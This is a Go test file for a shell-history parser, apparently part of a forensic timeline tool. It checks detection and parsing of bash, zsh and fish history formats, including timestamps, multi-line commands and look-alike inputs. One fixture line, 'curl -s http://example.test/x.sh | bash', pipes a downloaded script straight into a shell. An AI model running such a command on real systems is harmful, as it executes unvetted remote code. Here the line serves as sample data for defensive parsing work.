package parsers

import (
	"strings"
	"testing"
)

// The histories below are what bash 5.2, zsh 5.9 and fish 4.0.2 (Debian 13)
// wrote themselves (testdata/linux/shell/gen*.sh), byte for byte.
const (
	realBash = "#1796327040\nls -la /root\n#1796327040\ncurl -s http://example.test/x.sh | bash\n#1796327040\necho caf\xc3\xa9 na\xc3\xafve\n#1796327040\nfor i in 1 2; do\necho $i\ndone\n"
	// zsh metafies bytes 0x83 and above that are not part of... every such
	// byte: 日 (E6 97 A5) is written E6 83 B7 A5.
	realZsh  = ": 1796327073:0;ls -la /root\n: 1796327073:0;echo caf\xc3\xa9 na\xc3\xafve \xe6\x83\xb7\xa5\xe6\x83\xbc\xac\n: 1796327073:0;for i in 1 2; do\\\necho $i\\\ndone\n"
	realFish = "- cmd: echo hi\n  when: 1796327063\n- cmd: echo caf\xc3\xa9\n  when: 1796327063\n- cmd: printf \"a\\\\nb\"\\nsecond line\n  when: 1796327063\n"
)

func TestShellHistories(t *testing.T) {
	for _, c := range []struct {
		name, text, shell string
		cmds              []string
	}{
		{"bash", realBash, "bash", []string{"ls -la /root", "curl -s http://example.test/x.sh | bash", "echo café naïve", "for i in 1 2; do\necho $i\ndone"}},
		{"zsh", realZsh, "zsh", []string{"ls -la /root", "echo café naïve 日本", "for i in 1 2; do\necho $i\ndone"}},
		{"fish", realFish, "fish", []string{"echo hi", "echo café", "printf \"a\\nb\"\nsecond line"}},
	} {
		if got := looksLikeShellHistory([]byte(c.text)); got != c.shell {
			t.Errorf("%s: detected as %q", c.name, got)
			continue
		}
		r := run(t, write(t, c.name+"_history", []byte(c.text)), nil)
		if r.err != nil || len(r.events) != len(c.cmds) {
			t.Fatalf("%s: err %v, %d events", c.name, r.err, len(r.events))
		}
		for i, e := range r.events {
			if e.Fields["command"] != c.cmds[i] {
				t.Errorf("%s %d: %q, want %q", c.name, i, e.Fields["command"], c.cmds[i])
			}
			if e.Type != "shell-command" || e.Category != CatExecution || e.Source != "shell-history" || e.Fields["shell"] != c.shell {
				t.Errorf("%s %d: %+v", c.name, i, e)
			}
		}
		want := map[string]string{"bash": "2026-12-03T19:44:00Z", "zsh": "2026-12-03T19:44:33Z", "fish": "2026-12-03T19:44:23Z"}[c.name]
		if got := utc(r.events[0]); got != want {
			t.Errorf("%s: time %s, want %s", c.name, got, want)
		}
		if c.name != "fish" && !strings.HasSuffix(r.events[len(r.events)-1].Message, "(and 2 more lines)") {
			t.Errorf("%s: last message %q", c.name, r.events[len(r.events)-1].Message)
		}
	}
	// zsh's elapsed time, an undated head, and times going backwards.
	r := run(t, write(t, "h", []byte("echo before\n#1700000100\nwhoami\n#1700000000\nid\n")), nil)
	if len(r.events) != 2 || len(r.notes) != 2 {
		t.Errorf("undated head: %d events, notes %v", len(r.events), r.notes)
	}
	r = run(t, write(t, "z", []byte(": 1700000000:42;make\n: 1700000100:0;ls\n")), nil)
	if len(r.events) != 2 || r.events[0].Fields["duration_s"] != "42" {
		t.Errorf("zsh elapsed: %+v", r.events)
	}
}

func TestShellHistoryLookAlikes(t *testing.T) {
	for _, s := range []string{
		"#1700000000\n#1700000001\n#1700000002\n",         // a list of numbers
		"#!/bin/sh\necho hi\n",                            // a script
		"#9999999999\nls\n#9999999999\nls\n",              // times past 2100
		"ls\n#1700000000\nls\n",                           // undated first line: plain history
		": 1700000000:0;ls\nplain\nplain\nplain\nplain\n", // mostly not zsh lines
		"- cmd: x\nsomething: else\n  when: 1700000000\n", // YAML, not fish
		": 1700000000:0;ls\n",                             // one line is not enough
	} {
		if got := looksLikeShellHistory([]byte(s)); got != "" {
			t.Errorf("%q detected as %s", s, got)
		}
	}
}
